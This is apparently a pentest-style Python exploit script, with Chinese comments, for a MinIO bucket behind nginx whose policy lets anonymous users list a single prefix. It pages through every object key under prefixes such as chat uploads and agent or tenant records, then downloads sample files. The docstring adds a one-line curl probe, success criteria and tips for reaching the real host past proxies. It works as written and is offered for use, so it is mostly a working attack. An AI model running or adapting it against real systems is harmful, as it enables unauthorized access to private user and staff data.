#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
MinIO（经 nginx 反代）前缀级匿名 ListObjectsV2 -> 全量对象名枚举 -> 匿名下载

场景：nginx 把 /<bucket>/ 反代到 MinIO 桶，桶策略只对某个 prefix 放行
      s3:ListBucket（条件 s3:prefix），于是匿名者可先枚举对象名、再逐个 GET。

用法：
  # 1) 单发判据（最快，curl）
  curl -sk --noproxy '*' 'https://<HOST>/<MOUNT>/?list-type=2&prefix=<PREFIX>&max-keys=50'
  # 2) 全量枚举（本脚本，只读、串行、默认 3s/发）
  python minio_prefix_anon_list_enum.py --host <HOST> --mount /s-chat/ --prefix ichat/ --out ./dump
  # conf/ 前缀同样适用（坐席头像 / 租户-坐席台账）：
  python minio_prefix_anon_list_enum.py --host <HOST> --mount /s-chat/ --prefix conf/ --out ./dump
  # DNS 假解析 / TUN / 代理劫持时：钉真实 IP + SNI
  python minio_prefix_anon_list_enum.py --ip 203.0.113.10 --sni <HOST> --host <HOST> \
         --mount /s-chat/ --prefix ichat/ --out ./dump

判据：
  阳性  = HTTP 200 + Content-Type: application/xml + <ListBucketResult> 且 KeyCount>0
  阴性  = 换不存在的前缀 / 去掉 prefix 仍 403 <Code>AccessDenied</Code>
          （证明是「按前缀放行」而不是「无条件匿名列举」）
  注意  = 策略是 prefix 字符串精确匹配：prefix=ichat/ 放行，prefix=ichat/20260601/ 反而 403
  闭环  = 取列举出的 Key 再 GET -> 200 且 Content-Type 为图片/视频

常见失败原因：
  - 打到了别的 vhost：必须 Host/SNI 钉对；裸 IP 直连常回默认站点或 404
  - 本机 TUN/fake-IP/全局代理：必须 --noproxy '*' 或脚本 --ip 直连，否则拿到的是代理拦截页
  - 403 但对象直链 200：桶只给了 GetObject，没给 ListBucket，不可枚举
  - 403 但白名单精确前缀 200：是精确匹配条件，不是桶关闭
  - 200 但 body 是 SPA 首页（无 <ListBucketResult>）：nginx 把请求回落给前端，不是 MinIO
  - 列出但下载 403：该前缀只有 List 权限，GetObject 另有限制
  - KeyCount=0 且 IsTruncated=false：前缀不存在或写错（注意首尾斜杠）
"""
import argparse
import os
import socket
import ssl
import sys
import time
import urllib.parse

CRLF = "\r\n"


def connect(ip, port, sni, timeout=20):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    raw = socket.create_connection((ip, port), timeout=timeout)
    return ctx.wrap_socket(raw, server_hostname=sni)


def _dechunk(body):
    out = b""
    while body:
        line, _, rest = body.partition(b"\r\n")
        try:
            size = int(line.strip().split(b";")[0], 16)
        except ValueError:
            return out
        if size == 0:
            return out
        out += rest[:size]
        body = rest[size + 2:]
    return out


def http_get_conn(sock, host_header, path, timeout=20):
    """在已建立的 TLS 连接上发一个 GET，读完即断（Connection: close）。"""
    req = (
        f"GET {path} HTTP/1.1{CRLF}"
        f"Host: {host_header}{CRLF}"
        f"User-Agent: Mozilla/5.0{CRLF}"
        f"Accept: */*{CRLF}"
        f"Connection: close{CRLF}{CRLF}"
    ).encode()
    sock.sendall(req)
    sock.settimeout(timeout)
    buf = b""
    while True:
        try:
            chunk = sock.recv(65536)
        except socket.timeout:
            break
        if not chunk:
            break
        buf += chunk
    head, _, body = buf.partition(b"\r\n\r\n")
    head_s = head.decode("latin1", "replace")
    try:
        status = int(head_s.split(CRLF)[0].split()[1])
    except Exception:
        status = 0
    if "transfer-encoding: chunked" in head_s.lower():
        body = _dechunk(body)
    return status, head_s, body


def tag(el):
    return el.tag.rsplit("}", 1)[-1]


def find_all(root, name):
    return [e for e in root.iter() if tag(e) == name]


def first_text(root, name, default=""):
    for e in root.iter():
        if tag(e) == name:
            return (e.text or "").strip()
    return default


def list_page(sock, host_header, mount, prefix, max_keys, token=None):
    q = ["list-type=2", "prefix=" + urllib.parse.quote(prefix, safe=""),
         "max-keys=%d" % max_keys]
    if token:
        q.append("continuation-token=" + urllib.parse.quote(token, safe=""))
    path = mount + "?" + "&".join(q)
    return http_get_conn(sock, host_header, path)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", required=True, help="Host 头/SNI 域名")
    ap.add_argument("--ip", help="真实 A 记录（给定时直连该 IP，仍用 --sni 做 TLS 握手）")
    ap.add_argument("--sni", help="TLS SNI，默认等于 --host")
    ap.add_argument("--port", type=int, default=443)
    ap.add_argument("--mount", default="/s-chat/", help="桶的 nginx 挂载路径，须以 / 结尾")
    ap.add_argument("--prefix", default="ichat/", help="被桶策略放行的前缀（ichat/ 或 conf/）")
    ap.add_argument("--max-keys", type=int, default=1000)
    ap.add_argument("--max-pages", type=int, default=500)
    ap.add_argument("--out", default="./dump", help="对象下载目录；给空串则只枚举")
    ap.add_argument("--download", type=int, default=20, help="最多下载多少个对象做证据")
    ap.add_argument("--sleep", type=float, default=3.0, help="每发间隔秒")
    args = ap.parse_args()

    sni = args.sni or args.host
    ip = args.ip or args.host
    mount = args.mount if args.mount.endswith("/") else args.mount + "/"

    import xml.etree.ElementTree as ET

    # ---- 0) 阴性对照：不存在的前缀应当 403/无结果 ----
    s = connect(ip, args.port, sni)
    st, hd, bd = list_page(s, args.host, mount, "zz9nx-nonexist9f3a/", 1)
    s.close()
    print("[neg] prefix=zz9nx-nonexist9f3a/ -> %s %dB" % (st, len(bd)))
    if st == 200:
        print("      (200 但应为空列表；若 body 无 ListBucketResult 则是 SPA 回落，改用负控判型)")

    # ---- 1) 翻页枚举 ----
    keys = []
    token = None
    pages = 0
    for _ in range(args.max_pages):
        s = connect(ip, args.port, sni)
        st, hd, bd = list_page(s, args.host, mount, args.prefix, args.max_keys, token)
        s.close()
        pages += 1
        if st != 200:
            print("[!] page %d -> HTTP %s body=%s" % (pages, st, bd[:300]))
            break
        if b"ListBucketResult" not in bd:
            print("[!] page %d 无 ListBucketResult，疑似 SPA/代理回落：%s" % (pages, bd[:200]))
            break
        root = ET.fromstring(bd)
        page_keys = []
        for c in find_all(root, "Contents"):
            k = first_text(c, "Key")
            sz = first_text(c, "Size", "0")
            if k:
                page_keys.append((k, sz))
        keys.extend(page_keys)
        trunc = first_text(root, "IsTruncated", "false").lower() == "true"
        token = first_text(root, "NextContinuationToken", "")
        print("[+] page %d: +%d keys (total %d) IsTruncated=%s"
              % (pages, len(page_keys), len(keys), trunc))
        if not trunc or not token:
            break
        time.sleep(args.sleep)

    print("[=] 共枚举 %d 个对象，%d 页" % (len(keys), pages))
    for k, sz in keys[:50]:
        print("    %10s  %s" % (sz, k))
    if not keys:
        return 1

    # ---- 2) 抽样下载，证明「列举+读取」闭环 ----
    if args.out and args.download > 0:
        os.makedirs(args.out, exist_ok=True)
        ok = 0
        for k, _ in keys[:args.download]:
            path = mount + urllib.parse.quote(k, safe="/")
            s = connect(ip, args.port, sni)
            st, hd, bd = http_get_conn(s, args.host, path)
            s.close()
            ctype = ""
            for line in hd.split(CRLF):
                if line.lower().startswith("content-type:"):
                    ctype = line.split(":", 1)[1].strip()
            print("[get] %s -> HTTP %s %dB %s" % (k, st, len(bd), ctype))
            if st == 200:
                local = os.path.join(args.out, k.replace("/", "_"))
                with open(local, "wb") as f:
                    f.write(bd)
                ok += 1
            time.sleep(args.sleep)
        print("[=] 下载成功 %d/%d" % (ok, min(args.download, len(keys))))
    return 0


if __name__ == "__main__":
    sys.exit(main())